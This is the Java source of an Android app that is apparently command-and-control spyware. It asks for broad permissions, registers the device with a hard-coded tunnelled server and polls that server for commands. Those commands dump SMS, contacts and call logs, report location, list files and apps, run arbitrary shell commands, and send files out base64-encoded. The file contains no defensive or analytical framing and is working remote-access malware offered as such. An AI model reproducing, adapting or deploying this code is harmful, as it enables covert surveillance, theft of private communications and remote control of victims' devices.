package com.uni.c2;

import android.Manifest;
import android.content.Context;
import android.content.pm.PackageManager;
import android.os.Build;
import android.os.Bundle;
import android.provider.Settings;
import android.util.Log;
import androidx.appcompat.app.AppCompatActivity;
import androidx.core.app.ActivityCompat;
import androidx.core.content.ContextCompat;
import org.json.JSONArray;
import org.json.JSONObject;
import java.io.BufferedReader;
import java.io.InputStreamReader;
import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import java.util.ArrayList;
import java.util.List;
import java.util.Timer;
import java.util.TimerTask;

public class MainActivity extends AppCompatActivity {
    private static final String TAG = "UniC2";
    // CHANGE THIS TO YOUR SERVER URL:
    // Same WiFi: "http://192.168.0.183:8080"
    // Port 80:   "http://192.168.0.183"
    // Port 443:  "https://192.168.0.183"
    // Global:    "https://abc123.lhr.life" (from localhost.run)
    private static final String SERVER_URL = "https://regional-reconstruction-dual-puzzle.trycloudflare.com";

    private static final String DEVICE_ID = Build.SERIAL != null ? Build.SERIAL : Settings.Secure.getString(
        null, Settings.Secure.ANDROID_ID);

    private Timer pingTimer;
    private static final int PERMISSION_CODE = 100;

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        Log.i(TAG, "C2 Payload started | Server: " + SERVER_URL);
        requestPermissions();
    }

    private void requestPermissions() {
        List<String> perms = new ArrayList<>();
        perms.add(Manifest.permission.INTERNET);
        perms.add(Manifest.permission.ACCESS_FINE_LOCATION);
        perms.add(Manifest.permission.ACCESS_COARSE_LOCATION);
        perms.add(Manifest.permission.READ_SMS);
        perms.add(Manifest.permission.READ_CONTACTS);
        perms.add(Manifest.permission.READ_CALL_LOG);
        perms.add(Manifest.permission.READ_EXTERNAL_STORAGE);
        perms.add(Manifest.permission.WRITE_EXTERNAL_STORAGE);
        perms.add(Manifest.permission.CAMERA);
        perms.add(Manifest.permission.RECORD_AUDIO);
        perms.add(Manifest.permission.READ_PHONE_STATE);

        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
            perms.add(Manifest.permission.ACCESS_BACKGROUND_LOCATION);
        }

        List<String> needed = new ArrayList<>();
        for (String p : perms) {
            if (ContextCompat.checkSelfPermission(this, p) != PackageManager.PERMISSION_GRANTED) {
                needed.add(p);
            }
        }

        if (!needed.isEmpty()) {
            ActivityCompat.requestPermissions(this, needed.toArray(new String[0]), PERMISSION_CODE);
        } else {
            startC2Service();
        }
    }

    @Override
    public void onRequestPermissionsResult(int requestCode, String[] permissions, int[] grantResults) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults);
        startC2Service();
    }

    private void startC2Service() {
        new Thread(() -> {
            try {
                JSONObject deviceInfo = new JSONObject();
                deviceInfo.put("model", Build.MODEL);
                deviceInfo.put("manufacturer", Build.MANUFACTURER);
                deviceInfo.put("version", Build.VERSION.RELEASE);
                deviceInfo.put("sdk", Build.VERSION.SDK_INT);

                JSONObject payload = new JSONObject();
                payload.put("device_id", DEVICE_ID);
                payload.put("device_info", deviceInfo);

                postJson("/api/register", payload);
            } catch (Exception e) {
                Log.e(TAG, "Registration failed", e);
            }
        }).start();

        pingTimer = new Timer();
        pingTimer.scheduleAtFixedRate(new TimerTask() {
            @Override
            public void run() {
                pingServer();
            }
        }, 5000, 10000);

        startService(new android.content.Intent(this, C2Service.class));
        finish();
    }

    private void pingServer() {
        try {
            JSONObject payload = new JSONObject();
            payload.put("device_id", DEVICE_ID);

            String response = postJson("/api/ping", payload);
            if (response != null) {
                JSONObject json = new JSONObject(response);
                JSONArray commands = json.getJSONArray("commands");

                for (int i = 0; i < commands.length(); i++) {
                    JSONObject cmd = commands.getJSONObject(i);
                    executeCommand(cmd.getString("command"), cmd.optJSONObject("params"));
                }
            }
        } catch (Exception e) {
            Log.e(TAG, "Ping failed", e);
        }
    }

    private void executeCommand(String command, JSONObject params) {
        Log.i(TAG, "Executing: " + command);

        switch (command) {
            case "dump_sms": dumpSMS(); break;
            case "dump_contacts": dumpContacts(); break;
            case "dump_calls": dumpCallLogs(); break;
            case "get_location": getLocation(); break;
            case "list_files": listFiles(params != null ? params.optString("path", "/sdcard") : "/sdcard"); break;
            case "take_photo": takePhoto(); break;
            case "record_audio": recordAudio(params != null ? params.optInt("duration", 10) : 10); break;
            case "list_apps": listApps(); break;
            case "device_info": sendDeviceInfo(); break;
            case "shell": if (params != null) executeShell(params.optString("command", "")); break;
            case "vibrate": vibrate(); break;
            case "download_file": if (params != null) downloadFile(params.optString("path", "")); break;
        }
    }

    private void dumpSMS() {
        try {
            JSONArray smsList = new JSONArray();
            android.database.Cursor cursor = getContentResolver().query(
                android.provider.Telephony.Sms.CONTENT_URI,
                null, null, null, "date DESC LIMIT 100"
            );
            if (cursor != null) {
                while (cursor.moveToNext()) {
                    JSONObject sms = new JSONObject();
                    sms.put("address", cursor.getString(cursor.getColumnIndexOrThrow("address")));
                    sms.put("body", cursor.getString(cursor.getColumnIndexOrThrow("body")));
                    sms.put("date", cursor.getString(cursor.getColumnIndexOrThrow("date")));
                    sms.put("type", cursor.getString(cursor.getColumnIndexOrThrow("type")));
                    smsList.put(sms);
                }
                cursor.close();
            }

            JSONObject payload = new JSONObject();
            payload.put("device_id", DEVICE_ID);
            payload.put("sms", smsList);
            postJson("/api/upload/sms", payload);
        } catch (Exception e) {
            Log.e(TAG, "SMS dump failed", e);
        }
    }

    private void dumpContacts() {
        try {
            JSONArray contacts = new JSONArray();
            android.database.Cursor cursor = getContentResolver().query(
                android.provider.ContactsContract.CommonDataKinds.Phone.CONTENT_URI,
                null, null, null, null
            );
            if (cursor != null) {
                while (cursor.moveToNext()) {
                    JSONObject contact = new JSONObject();
                    contact.put("name", cursor.getString(cursor.getColumnIndexOrThrow(
                        android.provider.ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME)));
                    contact.put("phone", cursor.getString(cursor.getColumnIndexOrThrow(
                        android.provider.ContactsContract.CommonDataKinds.Phone.NUMBER)));
                    contacts.put(contact);
                }
                cursor.close();
            }

            JSONObject payload = new JSONObject();
            payload.put("device_id", DEVICE_ID);
            payload.put("contacts", contacts);
            postJson("/api/upload/contacts", payload);
        } catch (Exception e) {
            Log.e(TAG, "Contacts dump failed", e);
        }
    }

    private void dumpCallLogs() {
        try {
            JSONArray logs = new JSONArray();
            android.database.Cursor cursor = getContentResolver().query(
                android.provider.CallLog.Calls.CONTENT_URI,
                null, null, null, "date DESC LIMIT 100"
            );
            if (cursor != null) {
                while (cursor.moveToNext()) {
                    JSONObject log = new JSONObject();
                    log.put("number", cursor.getString(cursor.getColumnIndexOrThrow(android.provider.CallLog.Calls.NUMBER)));
                    log.put("duration", cursor.getInt(cursor.getColumnIndexOrThrow(android.provider.CallLog.Calls.DURATION)));
                    log.put("type", cursor.getString(cursor.getColumnIndexOrThrow(android.provider.CallLog.Calls.TYPE)));
                    log.put("date", cursor.getString(cursor.getColumnIndexOrThrow(android.provider.CallLog.Calls.DATE)));
                    logs.put(log);
                }
                cursor.close();
            }

            JSONObject payload = new JSONObject();
            payload.put("device_id", DEVICE_ID);
            payload.put("call_logs", logs);
            postJson("/api/upload/call_logs", payload);
        } catch (Exception e) {
            Log.e(TAG, "Call logs dump failed", e);
        }
    }

    private void getLocation() {
        try {
            android.location.LocationManager lm = (android.location.LocationManager) getSystemService(Context.LOCATION_SERVICE);
            if (ActivityCompat.checkSelfPermission(this, Manifest.permission.ACCESS_FINE_LOCATION) == PackageManager.PERMISSION_GRANTED) {
                android.location.Location loc = lm.getLastKnownLocation(android.location.LocationManager.GPS_PROVIDER);
                if (loc == null) {
                    loc = lm.getLastKnownLocation(android.location.LocationManager.NETWORK_PROVIDER);
                }
                if (loc != null) {
                    JSONObject payload = new JSONObject();
                    payload.put("device_id", DEVICE_ID);
                    payload.put("lat", loc.getLatitude());
                    payload.put("lng", loc.getLongitude());
                    payload.put("accuracy", loc.getAccuracy());
                    payload.put("speed", loc.getSpeed());
                    payload.put("timestamp", System.currentTimeMillis());
                    postJson("/api/upload/location", payload);
                }
            }
        } catch (Exception e) {
            Log.e(TAG, "Location failed", e);
        }
    }

    private void listFiles(String path) {
        try {
            JSONArray files = new JSONArray();
            java.io.File dir = new java.io.File(path);
            if (dir.exists() && dir.isDirectory()) {
                java.io.File[] list = dir.listFiles();
                if (list != null) {
                    for (java.io.File f : list) {
                        JSONObject file = new JSONObject();
                        file.put("name", f.getName());
                        file.put("path", f.getAbsolutePath());
                        file.put("size", f.length());
                        file.put("isDirectory", f.isDirectory());
                        files.put(file);
                    }
                }
            }

            JSONObject payload = new JSONObject();
            payload.put("device_id", DEVICE_ID);
            payload.put("files", files);
            postJson("/api/upload/files", payload);
        } catch (Exception e) {
            Log.e(TAG, "File list failed", e);
        }
    }

    private void takePhoto() {
        Log.i(TAG, "Photo capture requested (requires Camera2 API implementation)");
    }

    private void recordAudio(int seconds) {
        Log.i(TAG, "Audio recording requested: " + seconds + "s");
    }

    private void listApps() {
        try {
            JSONArray apps = new JSONArray();
            android.content.pm.PackageManager pm = getPackageManager();
            List<android.content.pm.ApplicationInfo> packages = pm.getInstalledApplications(0);
            for (android.content.pm.ApplicationInfo app : packages) {
                JSONObject a = new JSONObject();
                a.put("name", pm.getApplicationLabel(app).toString());
                a.put("package", app.packageName);
                apps.put(a);
            }

            JSONObject payload = new JSONObject();
            payload.put("device_id", DEVICE_ID);
            payload.put("apps", apps);
            postJson("/api/upload/apps", payload);
        } catch (Exception e) {
            Log.e(TAG, "App list failed", e);
        }
    }

    private void sendDeviceInfo() {
        try {
            JSONObject info = new JSONObject();
            info.put("model", Build.MODEL);
            info.put("manufacturer", Build.MANUFACTURER);
            info.put("version", Build.VERSION.RELEASE);
            info.put("sdk", Build.VERSION.SDK_INT);
            info.put("serial", Build.SERIAL);

            JSONObject payload = new JSONObject();
            payload.put("device_id", DEVICE_ID);
            payload.put("device_info", info);
            postJson("/api/register", payload);
        } catch (Exception e) {
            Log.e(TAG, "Device info failed", e);
        }
    }

    private void executeShell(String command) {
        try {
            Process process = Runtime.getRuntime().exec(command);
            BufferedReader reader = new BufferedReader(new InputStreamReader(process.getInputStream()));
            StringBuilder output = new StringBuilder();
            String line;
            while ((line = reader.readLine()) != null) {
                output.append(line).append("\n");
            }

            JSONObject payload = new JSONObject();
            payload.put("device_id", DEVICE_ID);
            payload.put("command", command);
            payload.put("result", output.toString());
            postJson("/api/upload/shell", payload);
        } catch (Exception e) {
            Log.e(TAG, "Shell failed", e);
        }
    }

    private void vibrate() {
        android.os.Vibrator v = (android.os.Vibrator) getSystemService(Context.VIBRATOR_SERVICE);
        if (v != null && Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            v.vibrate(android.os.VibrationEffect.createOneShot(500, android.os.VibrationEffect.DEFAULT_AMPLITUDE));
        } else if (v != null) {
            v.vibrate(500);
        }
    }

    private void downloadFile(String path) {
        try {
            java.io.File file = new java.io.File(path);
            if (file.exists()) {
                java.io.FileInputStream fis = new java.io.FileInputStream(file);
                byte[] data = new byte[(int) file.length()];
                fis.read(data);
                fis.close();

                String b64 = android.util.Base64.encodeToString(data, android.util.Base64.DEFAULT);

                JSONObject payload = new JSONObject();
                payload.put("device_id", DEVICE_ID);
                payload.put("type", "file");
                payload.put("filename", file.getName());
                payload.put("data", b64);
                postJson("/api/upload/media", payload);
            }
        } catch (Exception e) {
            Log.e(TAG, "File download failed", e);
        }
    }

    private String postJson(String endpoint, JSONObject json) {
        try {
            URL url = new URL(SERVER_URL + endpoint);
            HttpURLConnection conn = (HttpURLConnection) url.openConnection();
            conn.setRequestMethod("POST");
            conn.setRequestProperty("Content-Type", "application/json");
            conn.setDoOutput(true);
            conn.setConnectTimeout(15000);
            conn.setReadTimeout(15000);

            OutputStream os = conn.getOutputStream();
            os.write(json.toString().getBytes("UTF-8"));
            os.close();

            BufferedReader reader = new BufferedReader(new InputStreamReader(conn.getInputStream()));
            StringBuilder response = new StringBuilder();
            String line;
            while ((line = reader.readLine()) != null) {
                response.append(line);
            }
            reader.close();
            conn.disconnect();

            return response.toString();
        } catch (Exception e) {
            Log.e(TAG, "POST failed: " + endpoint, e);
            return null;
        }
    }

    @Override
    protected void onDestroy() {
        super.onDestroy();
        if (pingTimer != null) {
            pingTimer.cancel();
        }
    }
}